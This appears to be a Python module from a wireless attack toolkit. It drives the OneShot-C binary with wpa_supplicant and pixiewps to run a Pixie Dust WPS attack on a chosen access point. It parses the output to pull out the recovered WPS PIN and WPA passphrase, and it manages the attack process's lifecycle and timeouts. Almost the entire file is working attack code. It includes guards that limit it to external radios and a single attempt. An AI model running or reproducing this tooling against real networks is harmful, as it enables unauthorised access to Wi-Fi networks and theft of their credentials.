# -*- coding: utf-8 -*-
"""OneShot-C pixie fallback (managed mode, no monitor).

OneShot-C is the C rewrite of the old drygdryg/kimocoder OneShot: Pixie Dust +
static/vendor PIN prediction via wpa_supplicant + pixiewps. We drive the
compiled binary directly (tools/oneshot/oneshot). Online 10M PIN brute-force is
never used — only the single-shot -K pixie attempt.
"""
import os
import re
import select
import signal
import subprocess
import time

import config
from attack import interface as iface_mod
from attack import tools
from attack.model import AttackEvent, EventType

ONESHOT_DIR = os.path.join(config.PROJECT_DIR, "tools", "oneshot")
ONESHOT_BIN = os.path.join(ONESHOT_DIR, "oneshot")
ONESHOT_VULN = os.path.join(ONESHOT_DIR, "vulnwsc.txt")
ONESHOT_MAX_SEC = 45  # was 25 — cut off legitimate slow M1..M3 exchanges early

# OneShot-C's only success output is credential_print():
#   [+] WPS PIN: 45062193
#   [+] WPA PSK: hunter22
# Anchor on those exact markers. The loose "PSK"/"PIN" substrings above were
# matching wpa_supplicant debug lines ("Prefer PSK format key", "PSK1 hexdump",
# "Trying pin 12345670") and recording garbage ("format", "1", bogus pins).
_PIN_RE = re.compile(r"\[\+\]\s*WPS PIN\s*:\s*'?(\d{4,8})", re.I)
_PSK_RE = re.compile(r"\[\+\]\s*WPA PSK\s*:\s*'?(.+?)'?\s*$", re.I)


def available():
    return (os.path.isfile(ONESHOT_BIN)
            and os.access(ONESHOT_BIN, os.X_OK)
            and bool(tools.which("pixiewps", "/usr/bin/pixiewps"))
            and bool(tools.which("wpa_supplicant", "/sbin/wpa_supplicant",
                                 "/usr/sbin/wpa_supplicant")))


def _parse_creds(text):
    pin = psk = None
    for line in (text or "").splitlines():
        m = _PIN_RE.search(line)
        if m:
            pin = m.group(1)
        m = _PSK_RE.search(line)
        if m:
            psk = m.group(1).strip("'\"")
    return pin, psk


def _kill_group(proc):
    """Kill `oneshot` AND its children. The binary never calls its own quit()
    (oneshot.c:806), so its popen'd wpa_supplicant survives any normal exit or
    SIGTERM of the parent and keeps holding the interface — the root cause of
    the RTL8822BU hard-wedging after a few OneShot runs."""
    # Popen(start_new_session=True) makes this child's PID its process-group
    # ID. Do not look up a different group, or depend on the parent still
    # being alive: its wpa_supplicant may outlive it and keep stdout open.
    pgid = proc.pid
    if type(pgid) is not int or pgid <= 1:
        return
    for sig in (signal.SIGTERM, signal.SIGKILL):
        try:
            os.killpg(pgid, sig)
        except ProcessLookupError:
            break
        except OSError as e:
            tools.log("oneshot cleanup failed: %s" % e)
            break
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            pass
        # The parent exiting does not prove its children exited. Always send
        # SIGKILL to any remaining members of this child's dedicated group.
    try:
        proc.wait(timeout=3)
    except subprocess.TimeoutExpired:
        pass


def is_external(iface):
    """Fail closed when the requested radio is internal, missing or unknown."""
    return any(name == iface and driver not in
               (config.INTERNAL_DRIVER, "unknown", "", None)
               for name, driver in iface_mod.get_interfaces())


def kill_leftover_wpas(iface):
    """Safety net: pkill any wpa_supplicant still bound to `iface` (only ours
    ever runs -K with that single-interface form)."""
    if not iface:
        return
    try:
        subprocess.run(
            ["pkill", "-f", "wpa_supplicant .*-i%s " % iface],
            timeout=5)
    except Exception:  # noqa: BLE001
        pass


def run_pixie(iface, target, emit, stop_flag, timeout=60):
    """Managed-mode OneShot-C -K. Returns {ok, pin, psk, reason, t}."""
    bssid = target.get("bssid")
    essid = target.get("essid") or bssid
    if not available():
        return {"ok": False, "reason": "missing", "t": 0.0}
    if not iface or not bssid:
        return {"ok": False, "reason": "no iface", "t": 0.0}
    if not is_external(iface):
        tools.log("oneshot refused non-external iface: %s" % iface)
        return {"ok": False, "reason": "no external iface", "t": 0.0}
    if iface_mod.is_in_monitor(iface):
        return {"ok": False, "reason": "not managed", "t": 0.0}

    cmd = [ONESHOT_BIN, "-i", iface, "-b", bssid, "-K", "-v",
           "--vuln-list", ONESHOT_VULN]
    tools.log("oneshot spawn: %s" % " ".join(cmd))
    emit(AttackEvent(EventType.PHASE, essid=essid, bssid=bssid,
                     phase="OSHOT", countdown=timeout, cd_max=timeout))
    start = time.time()
    try:
        proc = subprocess.Popen(
            cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            stdin=subprocess.DEVNULL, bufsize=0, start_new_session=True)
    except Exception as e:  # noqa: BLE001
        return {"ok": False, "reason": str(e)[:20], "t": 0.0}

    buf = []
    pin = psk = None
    reason = "timeout"
    exit_code = None
    pending = b""
    fd = proc.stdout.fileno()

    def consume(line):
        nonlocal pin, psk, reason
        line = line.rstrip()
        if line:
            tools.log("oneshot: %s" % line[:200])
            buf.append(line)
        p, k = _parse_creds(line)
        if p is not None:
            pin = p
        if k is not None:
            psk = k
            reason = "ok"
            return True
        if re.search(r"No suitable network found|Unable to connect|"
                     r"Network not found", line, re.I):
            reason = "no ap"
            return True
        if re.search(r"WPS pin not found|Pixie.?Dust.*fail|"
                     r"offline attack failed", line, re.I):
            reason = "pixie fail"
            return True
        if "Not enough data to run Pixie Dust" in line:
            reason = "insufficient data"
            return True
        # NACK/WPS-FAIL end the initial exchange. single_connection() can
        # still run Pixiewps using the gathered data after that exchange.
        return False

    try:
        while (time.time() - start) < timeout:
            if stop_flag and stop_flag.is_set():
                reason = "cancelled"
                break
            left = max(0, int(timeout - (time.time() - start)))
            ready, _, _ = select.select([fd], [], [], 0.5)
            if not ready:
                emit(AttackEvent(EventType.PHASE, essid=essid, bssid=bssid,
                                 phase="OSHOT", countdown=left, cd_max=timeout))
                exit_code = proc.poll()
                if exit_code is not None:
                    break
                continue
            # TextIO.readline() can buffer data that select() cannot see, or
            # block past the deadline on a partial line. Read ready bytes and
            # retain partial lines ourselves instead.
            chunk = os.read(fd, 8192)
            if not chunk:
                exit_code = proc.poll()
                break
            lines = (pending + chunk).split(b"\n")
            pending = lines.pop()
            if any(consume(line.decode(errors="replace")) for line in lines):
                break
        else:
            reason = "timeout"
    finally:
        _kill_group(proc)

    rest = b""
    try:
        if proc.stdout:
            rest = proc.stdout.read() or b""
    except Exception:  # noqa: BLE001
        pass
    for line in (pending + rest).decode(errors="replace").splitlines():
        consume(line)
    proc.stdout.close()
    if reason == "timeout" and exit_code is not None:
        reason = "no result" if exit_code == 0 else "exit %s" % exit_code
    tools.log("oneshot done: iface=%s exit=%s reason=%s" % (
        iface, exit_code, reason))
    t = time.time() - start
    if psk is not None:
        return {"ok": True, "psk": psk, "pin": pin, "reason": "ok", "t": t}
    if pin is not None:
        return {"ok": True, "pin": pin, "psk": None, "reason": "ok", "t": t}
    return {"ok": False, "reason": reason, "t": t, "pin": pin, "psk": None}
